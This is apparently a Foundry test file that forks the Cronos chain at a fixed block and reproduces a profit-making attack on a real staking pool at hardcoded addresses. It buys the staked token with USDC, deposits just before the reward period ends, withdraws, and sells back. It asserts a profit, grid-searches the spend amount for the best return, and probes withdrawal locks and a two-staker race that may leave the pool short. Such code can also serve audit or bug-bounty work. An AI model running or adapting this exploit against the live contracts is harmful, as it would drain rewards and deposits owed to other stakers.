// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
interface IERC20y { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); }
interface IRoutery { function swapExactTokensForTokens(uint256,uint256,address[] calldata,address,uint256) external returns(uint256[] memory); }
interface ISCY {
    function deposit(uint256) external;
    function withdraw(uint256) external;
    function getPendingReward(address) external view returns(uint256);
    function userInfo(address) external view returns(uint256,uint256);
    function totalStaked() external view returns(uint256);
    function bonusEndBlock() external view returns(uint256);
    function rewardPerBlock() external view returns(uint256);
    function accTokenPerShare() external view returns(uint256);
}
contract EX54Live is Test {
    uint256 constant PIN = 113359899;
    address constant ATK = address(0xA11CE);
    address constant POOL = 0xc3c0E4CD5aA51090bd73cC07E6ecC48Aca6d8c68;
    address constant SINGLE = 0x0804702a4E749d39A35FDe73d1DF0B1f1D6b8347;
    address constant USDC = 0xc21223249CA28397B4B6541dfFaEcC539BfF0c59;
    address constant ROUTER = 0x145863Eb42Cf62847A6Ca784e6416C1682b1b2Ae;
    address constant PAIR = 0x0fBAB8A90CAC61b481530AAd3a64fE17B322C25d;
    function setUp() public { vm.createSelectFork("https://cronos.drpc.org", PIN); }

    function runAttack(uint256 spend) internal returns (int256 profit, uint256 singleBought, uint256 pending, uint256 finalUsdc, uint256 gasUsed) {
        uint256 snap=vm.snapshotState();
        deal(USDC, ATK, spend, false);
        vm.startPrank(ATK, ATK);
        IERC20y(USDC).approve(ROUTER, type(uint256).max);
        address[] memory pathBuy=new address[](2); pathBuy[0]=USDC; pathBuy[1]=SINGLE;
        uint256 g0=gasleft();
        IRoutery(ROUTER).swapExactTokensForTokens(spend,0,pathBuy,ATK,block.timestamp);
        singleBought=IERC20y(SINGLE).balanceOf(ATK);
        IERC20y(SINGLE).approve(POOL,type(uint256).max);
        ISCY(POOL).deposit(singleBought);
        uint256 end=ISCY(POOL).bonusEndBlock();
        vm.roll(end+1);
        vm.warp(block.timestamp + 2112000); // approx 24.4 days
        pending=ISCY(POOL).getPendingReward(ATK);
        ISCY(POOL).withdraw(singleBought);
        uint256 singleAfter=IERC20y(SINGLE).balanceOf(ATK);
        IERC20y(SINGLE).approve(ROUTER,type(uint256).max);
        address[] memory pathSell=new address[](2); pathSell[0]=SINGLE; pathSell[1]=USDC;
        IRoutery(ROUTER).swapExactTokensForTokens(singleAfter,0,pathSell,ATK,block.timestamp);
        gasUsed=g0-gasleft();
        finalUsdc=IERC20y(USDC).balanceOf(ATK);
        vm.stopPrank();
        profit=int256(finalUsdc)-int256(spend);
        vm.revertToState(snap);
    }

    function test_Reproduce746() public {
        (int256 p,uint256 sb,uint256 pend,uint256 fin,uint256 g)=runAttack(746e6);
        emit log_named_uint("single_bought",sb);
        emit log_named_uint("pending",pend);
        emit log_named_uint("final_usdc",fin);
        emit log_named_int("profit_6dec",p);
        emit log_named_uint("gas",g);
        assertGt(p,0);
    }

    function test_OptimizeGrid() public {
        uint256[16] memory xs=[uint256(100e6),200e6,300e6,400e6,500e6,600e6,700e6,746e6,800e6,900e6,1000e6,1200e6,1500e6,1800e6,2000e6,2100e6];
        for(uint i;i<xs.length;i++){
            (int256 p,uint256 sb,uint256 pend,uint256 fin,uint256 g)=runAttack(xs[i]);
            emit log_named_uint("spend",xs[i]);
            emit log_named_int("  profit",p);
            emit log_named_uint("  final",fin);
            emit log_named_uint("  pending",pend);
        }
    }

    function test_MaturityAndBlockTime() public {
        uint256 end=ISCY(POOL).bonusEndBlock();
        emit log_named_uint("pin",PIN);
        emit log_named_uint("bonusEnd",end);
        emit log_named_uint("blocksRemaining",end-PIN);
        emit log_named_uint("timestamp",block.timestamp);
        // test withdraw lock at end block exactly and end+1
        uint256 snap=vm.snapshotState();
        deal(SINGLE,ATK,1000e18,false);
        vm.startPrank(ATK,ATK);
        IERC20y(SINGLE).approve(POOL,type(uint256).max);
        ISCY(POOL).deposit(1000e18);
        vm.roll(end);
        (bool okEnd, bytes memory rEnd)=POOL.call(abi.encodeWithSignature("withdraw(uint256)",uint256(1000e18)));
        emit log_named_uint("withdraw_at_end_ok",okEnd?1:0);
        emit log_named_bytes("withdraw_at_end_ret",rEnd);
        vm.roll(end+1);
        uint256 pend=ISCY(POOL).getPendingReward(ATK);
        emit log_named_uint("pending_1000_single",pend);
        (bool okEnd1, bytes memory rEnd1)=POOL.call(abi.encodeWithSignature("withdraw(uint256)",uint256(1000e18)));
        emit log_named_uint("withdraw_at_end_plus1_ok",okEnd1?1:0);
        emit log_named_bytes("withdraw_at_end_plus1_ret",rEnd1);
        vm.stopPrank();
        vm.revertToState(snap);
    }

    function test_NegLateDeposit() public {
        uint256 snap=vm.snapshotState();
        deal(USDC,ATK,746e6,false);
        vm.startPrank(ATK,ATK);
        IERC20y(USDC).approve(ROUTER,type(uint256).max);
        address[] memory pb=new address[](2); pb[0]=USDC; pb[1]=SINGLE;
        IRoutery(ROUTER).swapExactTokensForTokens(746e6,0,pb,ATK,block.timestamp);
        uint256 sb=IERC20y(SINGLE).balanceOf(ATK);
        IERC20y(SINGLE).approve(POOL,type(uint256).max);
        ISCY(POOL).deposit(sb);
        uint256 end=ISCY(POOL).bonusEndBlock();
        vm.roll(end+1);
        vm.warp(block.timestamp+2112000);
        uint256 pend=ISCY(POOL).getPendingReward(ATK);
        ISCY(POOL).withdraw(sb);
        uint256 sa=IERC20y(SINGLE).balanceOf(ATK);
        IERC20y(SINGLE).approve(ROUTER,type(uint256).max);
        address[] memory ps=new address[](2); ps[0]=SINGLE; ps[1]=USDC;
        IRoutery(ROUTER).swapExactTokensForTokens(sa,0,ps,ATK,block.timestamp);
        uint256 fin=IERC20y(USDC).balanceOf(ATK);
        vm.stopPrank();
        emit log_named_uint("late_pending",pend);
        emit log_named_int("late_profit",int256(fin)-int256(746e6));
        vm.revertToState(snap);
        // negative control: deposit after end earns 0
        deal(SINGLE,ATK,1000e18,false);
        vm.startPrank(ATK,ATK);
        IERC20y(SINGLE).approve(POOL,type(uint256).max);
        ISCY(POOL).deposit(1000e18);
        vm.roll(end+100);
        uint256 pend2=ISCY(POOL).getPendingReward(ATK);
        emit log_named_uint("after_end_deposit_pending",pend2);
        vm.stopPrank();
        vm.revertToState(snap);
    }

    function test_EarlyWithdrawRevert() public {
        uint256 snap=vm.snapshotState();
        deal(SINGLE,ATK,1000e18,false);
        vm.startPrank(ATK,ATK);
        IERC20y(SINGLE).approve(POOL,type(uint256).max);
        ISCY(POOL).deposit(1000e18);
        (bool ok, bytes memory r)=POOL.call(abi.encodeWithSignature("withdraw(uint256)",uint256(1000e18)));
        emit log_named_uint("early_withdraw_ok",ok?1:0);
        emit log_named_bytes("early_withdraw_ret",r);
        vm.stopPrank();
        vm.revertToState(snap);
    }

    function test_RaceTwoStakers() public {
        uint256 snap=vm.snapshotState();
        address A=address(0xAAA1); address B=address(0xBBB2);
        deal(SINGLE,A,10_000_000e18,false); deal(SINGLE,B,10_000_000e18,false);
        vm.startPrank(A,A); IERC20y(SINGLE).approve(POOL,type(uint256).max); ISCY(POOL).deposit(10_000_000e18); vm.stopPrank();
        vm.startPrank(B,B); IERC20y(SINGLE).approve(POOL,type(uint256).max); ISCY(POOL).deposit(10_000_000e18); vm.stopPrank();
        uint256 end=ISCY(POOL).bonusEndBlock();
        vm.roll(end+1);
        vm.warp(block.timestamp+2112000);
        uint256 pA=ISCY(POOL).getPendingReward(A);
        uint256 pB=ISCY(POOL).getPendingReward(B);
        emit log_named_uint("pA",pA); emit log_named_uint("pB",pB);
        emit log_named_uint("bal_before_withdrawals",IERC20y(SINGLE).balanceOf(POOL));
        emit log_named_uint("totalStaked_before",ISCY(POOL).totalStaked());
        vm.prank(A); ISCY(POOL).withdraw(10_000_000e18);
        uint256 balMid=IERC20y(SINGLE).balanceOf(POOL);
        emit log_named_uint("bal_after_A",balMid);
        vm.prank(B);
        (bool okB, bytes memory rB)=POOL.call(abi.encodeWithSignature("withdraw(uint256)",uint256(10_000_000e18)));
        emit log_named_uint("B_second_withdraw_ok",okB?1:0);
        emit log_named_bytes("B_second_ret",rB);
        emit log_named_uint("bal_after_B",IERC20y(SINGLE).balanceOf(POOL));
        emit log_named_uint("B_single_final",IERC20y(SINGLE).balanceOf(B));
        emit log_named_uint("totalStaked_after",ISCY(POOL).totalStaked());
        vm.revertToState(snap);
    }

    function test_StateSnapshot() public {
        emit log_named_uint("pool_SINGLE",IERC20y(SINGLE).balanceOf(POOL));
        emit log_named_uint("totalStaked",ISCY(POOL).totalStaked());
        emit log_named_uint("bonusEnd",ISCY(POOL).bonusEndBlock());
        emit log_named_uint("rpb",ISCY(POOL).rewardPerBlock());
        emit log_named_uint("acc",ISCY(POOL).accTokenPerShare());
        emit log_named_uint("usdc_pair",IERC20y(USDC).balanceOf(PAIR));
        emit log_named_uint("single_pair",IERC20y(SINGLE).balanceOf(PAIR));
    }
}
